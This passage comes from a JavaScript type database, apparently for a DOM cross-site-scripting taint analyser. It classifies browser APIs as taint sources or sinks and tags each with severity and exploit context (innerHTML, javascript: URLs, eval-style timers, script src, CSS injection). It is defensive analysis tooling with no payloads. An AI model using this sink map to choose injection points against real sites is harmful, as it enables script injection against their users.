          restSink: { sink: 'url', severity: 'high', exploit: 'url-script' },
          effect: { kind: 'resource-load', resourceType: 'script', allArgs: true },
        },
        // setTimeout / setInterval: arg 0 is either a string
        // (code sink — unsafe-eval path) OR a callback
        // function. The callback variant needs interprocedural
        // walking so any sink inside the timer body shows up.
        setTimeout: {
          args: [{ sink: 'code', exploit: 'js-expression' }],
          callbackArgs: [0],
          callbackExtraArgsFrom: 2,
          returnType: 'Number',
          effect: { kind: 'code-eval', form: 'timer', timerName: 'setTimeout', codeArg: 0 },
        },
        setInterval: {
          args: [{ sink: 'code', exploit: 'js-expression' }],
          callbackArgs: [0],
          callbackExtraArgsFrom: 2,
          returnType: 'Number',
          effect: { kind: 'code-eval', form: 'timer', timerName: 'setInterval', codeArg: 0 },
        },
        clearTimeout:  {},
        clearInterval: {},
        queueMicrotask: { args: [{}], callbackArgs: [0] },
        requestAnimationFrame: { args: [{}], callbackArgs: [0], returnType: 'Number' },
        cancelAnimationFrame:  {},
        requestIdleCallback:   { args: [{}], callbackArgs: [0], returnType: 'Number' },
        cancelIdleCallback:    {},
        getSelection:          { returnType: 'Selection', nullable: true },
        getComputedStyle:      { args: [{}, {}], returnType: 'CSSStyleDeclaration' },
        matchMedia:            { args: [{}], returnType: 'Object' },
        reportError:           { args: [{}] },
        focus:                 {},
        blur:                  {},
        scroll:                {},
        scrollTo:              {},
        scrollBy:              {},
      },
    },

    // --- Element hierarchy ---
    Node: {
      extends: 'EventTarget',
      props: {
        // Baseline safe read/write. Subtypes (HTMLScriptElement,
        // HTMLStyleElement) override with stronger sinks. Carrying
        // sink:'text' here means unknown-tag writes resolve to the
        // safe baseline rather than scanning every subtype.
        textContent:     { sink: 'text', severity: 'safe' },
        nodeName:        { readType: 'String' },
        nodeType:        { readType: 'Number' },
        nodeValue:       { readType: 'String', nullable: true },
        isConnected:     { readType: 'Boolean' },
        baseURI:         { readType: 'String' },
        ownerDocument:   { readType: 'Document' },
        parentElement:   { readType: 'HTMLElement', nullable: true },
        parentNode:      { readType: 'Node', nullable: true },
        firstChild:      { readType: 'Node', nullable: true },
        lastChild:       { readType: 'Node', nullable: true },
        nextSibling:     { readType: 'Node', nullable: true },
        previousSibling: { readType: 'Node', nullable: true },
        childNodes:      { readType: 'NodeList' },
      },
      methods: {
        appendChild:  { args: [{}], returnType: 'Node' },
        insertBefore: { args: [{}, {}], returnType: 'Node' },
        removeChild:  { args: [{}], returnType: 'Node' },
        replaceChild: { args: [{}, {}], returnType: 'Node' },
        cloneNode:    { args: [{}], returnType: 'Node' },
        contains:     { args: [{}], returnType: 'Boolean' },
        hasChildNodes: { returnType: 'Boolean' },
        isSameNode:   { args: [{}], returnType: 'Boolean' },
        isEqualNode:  { args: [{}], returnType: 'Boolean' },
        compareDocumentPosition: { args: [{}], returnType: 'Number' },
        getRootNode:  { args: [{}], returnType: 'Node' },
        normalize:    {},
      },
    },
    CharacterData: {
      extends: 'Node',
      props: {
        data:   { readType: 'String' },
        length: { readType: 'Number' },
      },
      methods: {
        substringData: { args: [{}, {}], returnType: 'String' },
        appendData:    { args: [{}] },
        insertData:    { args: [{}, {}] },
        deleteData:    { args: [{}, {}] },
        replaceData:   { args: [{}, {}, {}] },
        remove:        {},
        before:        {},
        after:         {},
        replaceWith:   {},
      },
    },
    Text: {
      extends: 'CharacterData',
      props: {
        wholeText: { readType: 'String' },
      },
      methods: {
        splitText: { args: [{}], returnType: 'Text' },
      },
    },
    Comment: {
      extends: 'CharacterData',
    },
    DocumentFragment: {
      extends: 'Node',
      props: {
        children:          { readType: 'HTMLCollection' },
        firstElementChild: { readType: 'HTMLElement', nullable: true },
        lastElementChild:  { readType: 'HTMLElement', nullable: true },
        childElementCount: { readType: 'Number' },
      },
      methods: {
        getElementById:   { returnType: 'HTMLElement', nullable: true, domIdentity: 'arg:0' },
        querySelector:    { returnType: 'HTMLElement', nullable: true, domIdentity: 'arg:0' },
        querySelectorAll: { returnType: 'NodeList' },
        append:           {},
        prepend:          {},
        replaceChildren:  {},
      },
    },
    ShadowRoot: {
      extends: 'DocumentFragment',
      props: {
        innerHTML: { sink: 'html', exploit: 'html-innerHTML' },
        host:      { readType: 'HTMLElement' },
        styleSheets:        { readType: 'StyleSheetList' },
        adoptedStyleSheets: { readType: 'StyleSheetList' },
      },
      methods: {
        setHTMLUnsafe: {
          args: [{ sink: 'html', exploit: 'html-innerHTML' }],
          effect: { kind: 'html-write', method: 'setHTMLUnsafe', htmlArg: 0, inlineHtml: true },
        },
        getElementById:   { returnType: 'HTMLElement', nullable: true, domIdentity: 'arg:0' },
        querySelector:    { returnType: 'HTMLElement', nullable: true, domIdentity: 'arg:0' },
        querySelectorAll: { returnType: 'NodeList' },
      },
    },
    DOMTokenList: {
      iteratesType: 'String',
      props: {
        length: { readType: 'Number' },
        value:  { readType: 'String' },
      },
      methods: {
        item:     { args: [{}], returnType: 'String', nullable: true },
        contains: { args: [{}], returnType: 'Boolean' },
        add:      {},
        remove:   {},
        toggle:   { args: [{}, {}], returnType: 'Boolean' },
        replace:  { args: [{}, {}], returnType: 'Boolean' },
        supports: { args: [{}], returnType: 'Boolean' },
        forEach:  { args: [{}], callbackArgs: [0] },
        toString: { returnType: 'String' },
      },
    },
    CSSStyleDeclaration: {
      props: {
        cssText:            { sink: 'css', severity: 'medium', exploit: 'css-injection' },
        background:         { readType: 'String', sink: 'css', severity: 'low', exploit: 'css-injection' },
        backgroundImage:    { readType: 'String', sink: 'css', severity: 'low', exploit: 'css-injection' },
        mask:               { readType: 'String', sink: 'css', severity: 'low', exploit: 'css-injection' },
        maskImage:          { readType: 'String', sink: 'css', severity: 'low', exploit: 'css-injection' },
        cursor:             { readType: 'String', sink: 'css', severity: 'low', exploit: 'css-injection' },
        borderImage:        { readType: 'String', sink: 'css', severity: 'low', exploit: 'css-injection' },
        borderImageSource:  { readType: 'String', sink: 'css', severity: 'low', exploit: 'css-injection' },
        listStyle:          { readType: 'String', sink: 'css', severity: 'low', exploit: 'css-injection' },
        listStyleImage:     { readType: 'String', sink: 'css', severity: 'low', exploit: 'css-injection' },
        filter:             { readType: 'String', sink: 'css', severity: 'low', exploit: 'css-injection' },
        clipPath:           { readType: 'String', sink: 'css', severity: 'low', exploit: 'css-injection' },
        content:            { readType: 'String', sink: 'css', severity: 'low', exploit: 'css-injection' },
        length:             { readType: 'Number' },
        cssFloat:           { readType: 'String' },
        display:            { readType: 'String' },
        visibility:         { readType: 'String' },
        position:           { readType: 'String' },
        color:              { readType: 'String' },
        opacity:            { readType: 'String' },
        width:              { readType: 'String' },
        height:             { readType: 'String' },
        top:                { readType: 'String' },
        left:               { readType: 'String' },
        right:              { readType: 'String' },
        bottom:             { readType: 'String' },
        transform:          { readType: 'String' },
        transition:         { readType: 'String' },
        transitionDuration: { readType: 'String' },
        transitionDelay:    { readType: 'String' },
        animationDuration:  { readType: 'String' },
        animationDelay:     { readType: 'String' },
        overflow:           { readType: 'String' },
        overflowX:          { readType: 'String' },
        overflowY:          { readType: 'String' },
        borderTopWidth:     { readType: 'String' },
        borderRightWidth:   { readType: 'String' },
        borderBottomWidth:  { readType: 'String' },
        borderLeftWidth:    { readType: 'String' },
        marginTop:          { readType: 'String' },
        marginRight:        { readType: 'String' },
        marginBottom:       { readType: 'String' },
        marginLeft:         { readType: 'String' },
        paddingTop:         { readType: 'String' },
        paddingRight:       { readType: 'String' },
        paddingBottom:      { readType: 'String' },
        paddingLeft:        { readType: 'String' },
        boxSizing:          { readType: 'String' },
        zIndex:             { readType: 'String' },
        willChange:         { readType: 'String' },
        pointerEvents:      { readType: 'String' },
        fontSize:           { readType: 'String' },
        lineHeight:         { readType: 'String' },
      },
      methods: {
        setProperty:         { args: [{}, { sink: 'css', severity: 'low', exploit: 'css-injection' }] },
        getPropertyValue:    { args: [{}], returnType: 'String' },
        getPropertyPriority: { args: [{}], returnType: 'String' },
        removeProperty:      { args: [{}], returnType: 'String' },
        item:                { args: [{}], returnType: 'String' },
      },
    },
    Element: {
      extends: 'Node',
      props: {
        // innerHTML / outerHTML: HTML5 parser spec says
        // <script> tags injected here DO NOT execute. We use
        // the 'html-innerHTML' exploit context whose attempts
        // are event-handler shapes (img onerror, svg onload).
        innerHTML: { sink: 'html', exploit: 'html-innerHTML' },
        outerHTML: { sink: 'html', exploit: 'html-innerHTML' },
        // `dataset` is the canonical DOM state channel: code
        // stashes a value on an element in one handler and reads
        // it back in another. Its identity is derived from the
        // element's, so `getElementById("o").dataset` denotes the
        // same map on every evaluation.
        dataset:    { readType: 'DOMStringMap', domIdentity: 'derived' },
        attributes: { readType: 'NamedNodeMap' },
        id:         { readType: 'String' },
        className:  { readType: 'String' },
        classList:  { readType: 'DOMTokenList' },
        children:   { readType: 'HTMLCollection' },
        childElementCount: { readType: 'Number' },
        namespaceURI: { readType: 'String', nullable: true },
        prefix:     { readType: 'String', nullable: true },
        tagName:    { readType: 'String' },
        localName:  { readType: 'String' },
        shadowRoot: { readType: 'ShadowRoot' },
        style:      { readType: 'CSSStyleDeclaration' },
        scrollLeft:   { readType: 'Number' },
        scrollTop:    { readType: 'Number' },
        scrollWidth:  { readType: 'Number' },
        scrollHeight: { readType: 'Number' },
        clientLeft:   { readType: 'Number' },
        clientTop:    { readType: 'Number' },
        clientWidth:  { readType: 'Number' },
        clientHeight: { readType: 'Number' },
        firstElementChild:      { readType: 'HTMLElement', nullable: true },
        lastElementChild:       { readType: 'HTMLElement', nullable: true },
        nextElementSibling:     { readType: 'HTMLElement', nullable: true },
        previousElementSibling: { readType: 'HTMLElement', nullable: true },
      },
      methods: {
        insertAdjacentHTML: {
          args: [{}, { sink: 'html', exploit: 'html-innerHTML' }],
          effect: { kind: 'html-write', method: 'insertAdjacentHTML', positionArg: 0, htmlArg: 1, inlineHtml: true },
        },
        insertAdjacentElement: { args: [{}, {}], returnType: 'Element', nullable: true },
        insertAdjacentText:    { args: [{}, {}] },
        setHTMLUnsafe: {
          args: [{ sink: 'html', exploit: 'html-innerHTML' }],
          effect: { kind: 'html-write', method: 'setHTMLUnsafe', htmlArg: 0, inlineHtml: true },
        },
        attachShadow:       { args: [{}], returnType: 'ShadowRoot' },
        setAttribute: {
          // arg[0] is the attribute name, arg[1] is its value. The
          // per-attr sink classification lives on db.attrSinks so
          // it's reusable from both the call-site sinkIfArgEquals
          // handler AND the checkSinkSetAttribute (direct attr
          // write) code path. The sinkIfArgEquals.values object is
          // wired to db.attrSinks at DB finalisation time below,
          // so there's one source of truth.
          args: [{ sinkIfArgEquals: { arg: 1, values: null } }, {}],
          domStateWrite: { nameArg: 0, valueArg: 1, prefix: 'attr:' },
          effect: { kind: 'dom-attr-write', ns: false, attrArg: 0, valueArg: 1 },
        },
        setAttributeNS: {
          args: [{}, { sinkIfArgEquals: { arg: 2, values: null } }, {}],
          domStateWrite: { nameArg: 1, valueArg: 2, prefix: 'attr:' },
          effect: { kind: 'dom-attr-write', ns: true, attrArg: 1, valueArg: 2 },
        },
        removeAttribute:   { args: [{}], domStateDelete: { nameArg: 0, prefix: 'attr:' } },
        removeAttributeNS: { args: [{}, {}], domStateDelete: { nameArg: 1, prefix: 'attr:' } },
        getAttribute:    {
          args: [{}], returnType: 'String', nullable: true,
          // Attributes are DOM state: a value written by
          // analyzed code via setAttribute is read back here
          // exactly, instead of degrading to an opaque
          // `dom-state` read.
          domStateRead: { nameArg: 0, prefix: 'attr:' },
        },
        getAttributeNS: {
          args: [{}, {}], returnType: 'String', nullable: true,
          domStateRead: { nameArg: 1, prefix: 'attr:' },
        },
        // DOM queries on an element return NodeList /
        // HTMLCollection — same typed-iterable semantics as
        // the Document-level equivalents.
        querySelector:     { returnType: 'HTMLElement', nullable: true, domIdentity: 'arg:0' },
        querySelectorAll:  { returnType: 'NodeList' },
        getElementsByTagName:   { returnType: 'HTMLCollection' },
        getElementsByTagNameNS: { returnType: 'HTMLCollection' },
        getElementsByClassName: { returnType: 'HTMLCollection' },
        closest:           { returnType: 'HTMLElement', nullable: true },
        matches:           { args: [{}], returnType: 'Boolean' },
        webkitMatchesSelector: { args: [{}], returnType: 'Boolean' },
        msMatchesSelector:     { args: [{}], returnType: 'Boolean' },
        hasAttribute:      { args: [{}], returnType: 'Boolean' },
        hasAttributeNS:    { args: [{}, {}], returnType: 'Boolean' },
        hasAttributes:     { returnType: 'Boolean' },
        getAttributeNames: { returnType: 'Array', innerType: 'String' },
        getAttributeNode:    { args: [{}], returnType: 'Attr', nullable: true },
        getAttributeNodeNS:  { args: [{}, {}], returnType: 'Attr', nullable: true },
        setAttributeNode:    { args: [{}], returnType: 'Attr', nullable: true },
        setAttributeNodeNS:  { args: [{}], returnType: 'Attr', nullable: true },
        removeAttributeNode: { args: [{}], returnType: 'Attr' },
        toggleAttribute:     { args: [{}, {}], returnType: 'Boolean' },
        append:            {},
        prepend:           {},
        before:            {},
        after:             {},
        replaceWith:       {},
        replaceChildren:   {},
        remove:            {},
        getBoundingClientRect: { returnType: 'DOMRect' },
        getClientRects:        { returnType: 'Array' },
        scrollIntoView:        {},
        scroll:                {},
        scrollTo:              {},
        scrollBy:              {},
      },
    },
    // Element.dataset's map. It declares no properties: every
    // key is user-chosen, so reads resolve through the element's
    // DOM cell (a value analyzed code wrote) or fall back to the
    // opaque `dom-state` read.
    DOMStringMap: { selfSource: null },
    HTMLElement: {
      extends: 'Element',
      props: {
        title:             { readType: 'String' },
        lang:              { readType: 'String' },
        nonce:             { readType: 'String' },
        dir:               { readType: 'String' },
        accessKey:         { readType: 'String' },
        contentEditable:   { readType: 'String' },
        isContentEditable: { readType: 'Boolean' },
        inputMode:         { readType: 'String' },
        enterKeyHint:      { readType: 'String' },
        innerText:         { readType: 'String' },
        hidden:            { readType: 'Boolean' },
        draggable:         { readType: 'Boolean' },
        spellcheck:        { readType: 'Boolean' },
        autofocus:         { readType: 'Boolean' },
        inert:             { readType: 'Boolean' },
        tabIndex:          { readType: 'Number' },
        offsetParent:      { readType: 'HTMLElement', nullable: true },
        offsetTop:         { readType: 'Number' },
        offsetLeft:        { readType: 'Number' },
        offsetWidth:       { readType: 'Number' },
        offsetHeight:      { readType: 'Number' },
      },
      methods: {
        focus: {},
        blur:  {},
        click: {},
      },
    },
    HTMLIFrameElement: {
      extends: 'HTMLElement',
      props: {
        src:             { sink: 'url',  exploit: 'url-javascript-scheme' },
        srcdoc:          { sink: 'html', exploit: 'html-document-write'   },
        contentWindow:   { readType: 'Window' },
        contentDocument: { readType: 'Document' },
      },
    },
    HTMLScriptElement: {
      extends: 'HTMLElement',
      props: {
        src:            { sink: 'url',  exploit: 'url-script', readType: 'String' },
        href:           { sink: 'url',  exploit: 'url-script', readType: 'String' },
        'xlink:href':   { sink: 'url',  exploit: 'url-script', readType: 'String' },
        textContent:    { sink: 'code', exploit: 'js-expression', readType: 'String' },
        text:           { sink: 'code', exploit: 'js-expression', readType: 'String' },
        innerText:      { sink: 'code', exploit: 'js-expression', readType: 'String' },
        type:           { readType: 'String' },
        noModule:       { readType: 'Boolean' },
        async:          { readType: 'Boolean' },
        defer:          { readType: 'Boolean' },
        crossOrigin:    { readType: 'String', nullable: true },
        referrerPolicy: { readType: 'String' },
        integrity:      { readType: 'String' },
        charset:        { readType: 'String' },
      },
      methods: {
        appendChild:     { args: [{ sink: 'code', exploit: 'js-expression' }], returnType: 'Node' },
        insertBefore:    { args: [{ sink: 'code', exploit: 'js-expression' }, {}], returnType: 'Node' },
        replaceChild:    { args: [{ sink: 'code', exploit: 'js-expression' }, {}], returnType: 'Node' },
        append:          { args: [{ sink: 'code', exploit: 'js-expression' }], restSink: { sink: 'code', exploit: 'js-expression' } },
        prepend:         { args: [{ sink: 'code', exploit: 'js-expression' }], restSink: { sink: 'code', exploit: 'js-expression' } },
        replaceChildren: { args: [{ sink: 'code', exploit: 'js-expression' }], restSink: { sink: 'code', exploit: 'js-expression' } },
        insertAdjacentText: { args: [{}, { sink: 'code', exploit: 'js-expression' }] },
      },
    },
    HTMLEmbedElement: {
      extends: 'HTMLElement',
      props: { src: { sink: 'url', exploit: 'url-script' } },
    },
    HTMLObjectElement: {
      extends: 'HTMLElement',
      props: {
        data:            { sink: 'url', exploit: 'url-script' },
        contentWindow:   { readType: 'Window' },
        contentDocument: { readType: 'Document' },
      },
    },
    HTMLFrameElement: {
      extends: 'HTMLElement',
      props: {
        src:             { sink: 'url', exploit: 'url-javascript-scheme' },
        contentWindow:   { readType: 'Window' },
        contentDocument: { readType: 'Document' },
      },
    },
    HTMLAnchorElement: {
      extends: 'HTMLElement',
      props: {
        href:     { sink: 'url', exploit: 'url-javascript-scheme', readType: 'String' },
        protocol: { sink: 'navigation', exploit: 'url-javascript-scheme', readType: 'String' },
        origin:   { readType: 'String' },
        host:     { readType: 'String' },
        hostname: { readType: 'String' },
        port:     { readType: 'String' },
        pathname: { readType: 'String' },
        search:   { readType: 'String' },
        hash:     { readType: 'String' },
        username: { readType: 'String' },
        password: { readType: 'String' },
      },
    },
    HTMLAreaElement: {
      extends: 'HTMLElement',
      props: {
        href:     { sink: 'url', exploit: 'url-javascript-scheme', readType: 'String' },
        protocol: { sink: 'navigation', exploit: 'url-javascript-scheme', readType: 'String' },
        origin:   { readType: 'String' },
        host:     { readType: 'String' },
        hostname: { readType: 'String' },
        port:     { readType: 'String' },
        pathname: { readType: 'String' },
        search:   { readType: 'String' },
        hash:     { readType: 'String' },
        username: { readType: 'String' },
        password: { readType: 'String' },
      },
    },
    HTMLBaseElement: {
      extends: 'HTMLElement',
      props: { href: { sink: 'url', exploit: 'url-script' } },
    },
    HTMLLinkElement: {
      extends: 'HTMLElement',
      props: {
        href:        { sink: 'url', exploit: 'url-script' },
        rel:         { readType: 'String' },
        as:          { readType: 'String' },
        imageSrcset: { readType: 'String' },
        sheet:       { readType: 'CSSStyleSheet' },
      },
    },
    HTMLMetaElement: {
      extends: 'HTMLElement',
      props: { content: { sink: 'url', severity: 'medium', exploit: 'meta-refresh' } },
    },
    HTMLFormElement: {
      extends: 'HTMLElement',
      props: {
        action:   { sink: 'url', exploit: 'url-javascript-scheme' },
        elements: { readType: 'HTMLCollection' },
        length:   { readType: 'Number' },
        name:     { readType: 'String' },
        method:   { readType: 'String' },
      },
      methods: {
        submit:        {},
        reset:         {},
        checkValidity: { returnType: 'Boolean' },
        reportValidity:{ returnType: 'Boolean' },
      },
    },
    HTMLInputElement: {
      extends: 'HTMLElement',
      props: {
        formAction:         { sink: 'url', severity: 'medium', exploit: 'url-javascript-scheme' },
        files:              { readType: 'FileList' },
        form:               { readType: 'HTMLFormElement', nullable: true },
        type:               { readType: 'String' },
        name:               { readType: 'String' },
        value:              { readType: 'String' },
        defaultValue:       { readType: 'String' },
        placeholder:        { readType: 'String' },
        accept:             { readType: 'String' },
        autocomplete:       { readType: 'String' },
        selectionDirection: { readType: 'String', nullable: true },
        checked:            { readType: 'Boolean' },
        defaultChecked:     { readType: 'Boolean' },
        disabled:           { readType: 'Boolean' },
        readOnly:           { readType: 'Boolean' },
        required:           { readType: 'Boolean' },
        multiple:           { readType: 'Boolean' },
        indeterminate:      { readType: 'Boolean' },
        selectionStart:     { readType: 'Number', nullable: true },
        selectionEnd:       { readType: 'Number', nullable: true },
        maxLength:          { readType: 'Number' },
        minLength:          { readType: 'Number' },
        size:               { readType: 'Number' },
      },
      methods: {
        select:            {},
        setSelectionRange: { args: [{}, {}, {}] },
        setRangeText:      { args: [{}, {}, {}, {}] },
        checkValidity:     { returnType: 'Boolean' },
        reportValidity:    { returnType: 'Boolean' },
        setCustomValidity: { args: [{}] },
      },
    },
    HTMLTextAreaElement: {
      extends: 'HTMLElement',
      props: {
        form:               { readType: 'HTMLFormElement', nullable: true },
        type:               { readType: 'String' },
        name:               { readType: 'String' },
        value:              { readType: 'String' },
        defaultValue:       { readType: 'String' },
        placeholder:        { readType: 'String' },
        selectionDirection: { readType: 'String', nullable: true },
        disabled:           { readType: 'Boolean' },
        readOnly:           { readType: 'Boolean' },
        required:           { readType: 'Boolean' },
        selectionStart:     { readType: 'Number' },
        selectionEnd:       { readType: 'Number' },
        rows:               { readType: 'Number' },
        cols:               { readType: 'Number' },
        maxLength:          { readType: 'Number' },
        minLength:          { readType: 'Number' },
      },
      methods: {
        select:            {},
        setSelectionRange: { args: [{}, {}, {}] },
        setRangeText:      { args: [{}, {}, {}, {}] },
        checkValidity:     { returnType: 'Boolean' },
        reportValidity:    { returnType: 'Boolean' },
        setCustomValidity: { args: [{}] },
      },
    },
    HTMLSelectElement: {
      extends: 'HTMLElement',
      props: {
        form:          { readType: 'HTMLFormElement', nullable: true },
        type:          { readType: 'String' },
        name:          { readType: 'String' },
        value:         { readType: 'String' },
        disabled:      { readType: 'Boolean' },
        multiple:      { readType: 'Boolean' },
        required:      { readType: 'Boolean' },
        selectedIndex: { readType: 'Number' },
        length:        { readType: 'Number' },
        size:          { readType: 'Number' },
        options:       { readType: 'HTMLCollection', innerType: 'HTMLOptionElement' },
        selectedOptions: { readType: 'HTMLCollection', innerType: 'HTMLOptionElement' },
      },
      methods: {
        add:               { args: [{}, {}] },
        remove:            { args: [{}] },
        item:              { args: [{}], returnType: 'HTMLOptionElement', nullable: true },
        namedItem:         { args: [{}], returnType: 'HTMLOptionElement', nullable: true },
        checkValidity:     { returnType: 'Boolean' },
        reportValidity:    { returnType: 'Boolean' },
        setCustomValidity: { args: [{}] },
      },
    },
    HTMLOptionElement: {
      extends: 'HTMLElement',
      props: {
        form:            { readType: 'HTMLFormElement', nullable: true },
        value:           { readType: 'String' },
        text:            { readType: 'String' },
        label:           { readType: 'String' },
        disabled:        { readType: 'Boolean' },
        selected:        { readType: 'Boolean' },
        defaultSelected: { readType: 'Boolean' },
        index:           { readType: 'Number' },
      },
    },
    HTMLButtonElement: {
      extends: 'HTMLElement',
      props: {
        formAction: { sink: 'url', severity: 'medium', exploit: 'url-javascript-scheme' },
        form:       { readType: 'HTMLFormElement', nullable: true },
        type:       { readType: 'String' },
        name:       { readType: 'String' },
        value:      { readType: 'String' },
        disabled:   { readType: 'Boolean' },
      },
    },
    HTMLStyleElement: {
      extends: 'HTMLElement',
      props: {
        textContent: { sink: 'css', exploit: 'css-injection' },
        innerText:   { sink: 'css', exploit: 'css-injection' },
        sheet:       { readType: 'CSSStyleSheet' },
      },
      methods: {
        appendChild:     { args: [{ sink: 'css', exploit: 'css-injection' }], returnType: 'Node' },
        insertBefore:    { args: [{ sink: 'css', exploit: 'css-injection' }, {}], returnType: 'Node' },
        replaceChild:    { args: [{ sink: 'css', exploit: 'css-injection' }, {}], returnType: 'Node' },
        append:          { args: [{ sink: 'css', exploit: 'css-injection' }], restSink: { sink: 'css', exploit: 'css-injection' } },
        prepend:         { args: [{ sink: 'css', exploit: 'css-injection' }], restSink: { sink: 'css', exploit: 'css-injection' } },
        replaceChildren: { args: [{ sink: 'css', exploit: 'css-injection' }], restSink: { sink: 'css', exploit: 'css-injection' } },
      },
    },
    HTMLImageElement:  { extends: 'HTMLElement', props: { src: { readType: 'String' } } },
    HTMLVideoElement:  { extends: 'HTMLElement', props: { src: { readType: 'String' } } },
    HTMLAudioElement:  { extends: 'HTMLElement', props: { src: { readType: 'String' } } },
    HTMLSourceElement: { extends: 'HTMLElement', props: { src: { readType: 'String' } } },
    HTMLTrackElement:  { extends: 'HTMLElement', props: { src: { readType: 'String' } } },
    HTMLTemplateElement: { extends: 'HTMLElement', props: { content: { readType: 'DocumentFragment' } } },
    HTMLCanvasElement: {
      extends: 'HTMLElement',
      props: { width: { readType: 'Number' }, height: { readType: 'Number' } },
      methods: { getContext: {}, toDataURL: { returnType: 'String' }, toBlob: {} },
    },
    HTMLDialogElement: {
      extends: 'HTMLElement',
      props: { open: { readType: 'Boolean' }, returnValue: { readType: 'String' } },
      methods: { show: {}, showModal: {}, close: {}, requestClose: {} },
    },
    HTMLCollection: {
      // Element-typed iterable: `.forEach(el => ...)` binds
      // `el` as an HTMLElement (see typed-iterable handler
      // in applyMethod).
      iteratesType: 'HTMLElement',
      props: {
        length: { readType: 'Number' },
      },
      methods: {
        item:         { returnType: 'HTMLElement' },
        namedItem:    { returnType: 'HTMLElement' },
      },
    },
    NodeList: {
      iteratesType: 'HTMLElement',
      props: {
        length: { readType: 'Number' },
      },
      methods: {
        item:    { returnType: 'HTMLElement' },
        forEach: { args: [{ usesReceiverIteratesType: true }], callbackArgs: [0] },
        entries: {},
        keys:    {},
        values:  {},
      },
    },

    // --- Network types ---
    Response: {
      props: {
        ok:         { readType: 'Boolean' },
        status:     { readType: 'Number' },
        statusText: { readType: 'String' },
        url:        { source: 'url', readType: 'String' },
        headers:    { readType: 'Headers' },
        body:       { source: 'network', readType: 'ReadableStream' },
        bodyUsed:   { readType: 'Boolean' },
        redirected: { readType: 'Boolean' },
        type:       { readType: 'String' },
      },
      methods: {
        // Each body-reader method returns Promise<T> — the
        // walker reads `innerType` when it sees a `.then(cb)`
        // or `await` on the result chain so `cb` / the awaited
        // value is typed correctly.
        json:        { source: 'network', delivery: 'network-response', returnType: 'Promise', innerType: 'Object', jsonDecoded: true },
        text:        { source: 'network', delivery: 'network-response', returnType: 'Promise', innerType: 'String' },
        blob:        { source: 'network', returnType: 'Promise', innerType: 'Blob' },
        arrayBuffer: { source: 'network', returnType: 'Promise', innerType: 'ArrayBuffer' },
        formData:    { source: 'network', returnType: 'Promise', innerType: 'FormData' },
        bytes:       { source: 'network', returnType: 'Promise', innerType: 'Uint8Array' },
        clone:       { returnType: 'Response' },
      },
    },
    // Promise<T>: `innerType` on the chain binding records T.
    // `.then(cb)` dispatches the callback with a typed first
    // arg whose typeName is the innerType. `.catch/finally`
    // don't expose the resolved value's type the same way.
    XMLHttpRequest: {
      extends: 'EventTarget',
      props: {
        responseText:     { source: 'network', readType: 'String' },
        response:         { source: 'network' },
        responseXML:      { source: 'network', readType: 'Document', nullable: true },
        status:           { readType: 'Number' },
        statusText:       { readType: 'String' },
        withCredentials:  { readType: 'Boolean' },
        readyState:       { readType: 'Number' },
        responseType:     { readType: 'String' },
        responseURL:      { source: 'url', readType: 'String' },
        timeout:          { readType: 'Number' },
        upload:           { readType: 'EventTarget' },
        onload:           {},
        onerror:          {},
        onabort:          {},
        ontimeout:        {},
        onreadystatechange: {},
      },
      methods: {
        open: {
          args: [{}, {}],
          effect: { kind: 'network-request', transport: 'XMLHttpRequest', urlArg: 1, methodArg: 0 },
        },
        send: {
          args: [{}],
          effect: { kind: 'network-request', transport: 'XMLHttpRequest', xhrOp: 'send' },
        },
        setRequestHeader: {
          args: [{}, {}],
          effect: { kind: 'network-request', transport: 'XMLHttpRequest', xhrOp: 'setRequestHeader' },
        },
        getResponseHeader:     { args: [{}], returnType: 'String', nullable: true },
        getAllResponseHeaders: { returnType: 'String' },
        overrideMimeType:      { args: [{}] },
        abort:                 {},
      },
    },
    WebSocket: {
      extends: 'EventTarget',
      methods: {
        send:  { args: [{}], effect: { kind: 'network-request', transport: 'WebSocket', wsOp: 'send', bodyArg: 0 } },
        close: {},
      },
    },
    EventSource: {
      extends: 'EventTarget',
      eventTypes: { '*': 'MessageEvent', open: 'Event', error: 'Event' },
      methods: {
        close: {},
      },
    },
    WebTransport: {
      extends: 'Object',
      props: {
        ready:                        { readType: 'Promise' },
        closed:                       { readType: 'Promise' },
        incomingBidirectionalStreams: { readType: 'ReadableStream' },
        incomingUnidirectionalStreams:{ readType: 'ReadableStream' },
        datagrams:                    { readType: 'Object' },
      },
      methods: {
        close:                     {},
        createBidirectionalStream: { returnType: 'Promise' },
        createUnidirectionalStream:{ returnType: 'Promise' },
      },
    },

    // --- Browser-specific global callables (ES callables live in es-typedb.js) ---
    GlobalSetTimeout: {
      // Arg 0 is either a code-string (sink: 'code') or a
      // callback function. callbackArgs: [0] tells the engine
      // to walk the callback when it's a function value.
      call: {
        args: [{ sink: 'code', severity: 'high', exploit: 'js-expression' }, {}],
        callbackArgs: [0],
        callbackExtraArgsFrom: 2,
        effect: { kind: 'code-eval', form: 'timer', timerName: 'setTimeout', codeArg: 0 },
      },
    },
    GlobalSetInterval: {
      call: {
        args: [{ sink: 'code', severity: 'high', exploit: 'js-expression' }, {}],
        callbackArgs: [0],
        callbackExtraArgsFrom: 2,
        effect: { kind: 'code-eval', form: 'timer', timerName: 'setInterval', codeArg: 0 },
      },
    },
    GlobalFetch: {
      // `fetch(...)` returns Promise<Response>. The walker
      // attaches `innerType: 'Response'` to the result chain
      // so `.then(r => r.json())` types `r` as Response. The
      // `source: 'network'` label is applied to the Promise
      // itself (matches the legacy TAINT_SOURCE_CALLS
      // behaviour that treats the call result as attacker-
      // influenced data).
      call: {
        source: 'network',
        returnType: 'Promise',
        innerType: 'Response',
        effect: { kind: 'network-request', transport: 'fetch', urlArg: 0, initArg: 1 },
      },
    },
    GlobalXMLHttpRequestCtor: {
      construct: { source: 'network', returnType: 'XMLHttpRequest' },
    },
    // Constructor singletons for common instance types. These
    // let `new FileReader()` / `new WebSocket(url)` / etc.
    // resolve to their instance type at binding-tag time.
    GlobalFileReaderCtor: {
      construct: { returnType: 'FileReader' },
    },
    GlobalWebSocketCtor: {
      construct: {
        source: 'network',
        returnType: 'WebSocket',
        effect: { kind: 'network-request', transport: 'WebSocket', urlArg: 0 },
      },
    },
    GlobalEventSourceCtor: {
      construct: {
        source: 'network',
        returnType: 'EventSource',
        effect: { kind: 'network-request', transport: 'EventSource', urlArg: 0 },
      },
    },
    GlobalWebTransportCtor: {
      builtinName: 'WebTransport',
      construct: {
        source: 'network',
        returnType: 'WebTransport',
        effect: { kind: 'network-request', transport: 'WebTransport', urlArg: 0 },
      },
    },
    GlobalURLCtor: {
      builtinName: 'URL',
      construct: { returnType: 'URL' },
      methods: {
